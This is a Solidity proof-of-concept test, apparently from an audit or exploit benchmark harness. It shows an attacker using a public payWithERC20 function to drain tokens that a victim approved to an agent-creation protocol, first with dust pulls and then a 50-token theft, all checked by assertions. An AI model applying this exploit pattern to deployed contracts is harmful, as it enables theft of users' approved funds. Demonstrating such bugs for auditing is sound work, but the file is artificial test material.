// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Normal protocol setup: enable payment token and set agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves the protocol for normal agent creation.
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);

        // Register watched accounts before the attack transfers.
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Attack: repeated dust pulls, then a realistic drain, all via public payWithERC20.
        vm.startPrank(ATTACKER);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.payWithERC20(address(mockToken), 1, VICTIM, ATTACKER);
        }
        blueprint.payWithERC20(address(mockToken), 50e18, VICTIM, ATTACKER);
        vm.stopPrank();

        // Harmful outcome: victim loses funds and attacker gains them.
        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 50e18 - 5, "victim not drained");
        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 50e18 + 5, "attacker not enriched");
    }
}
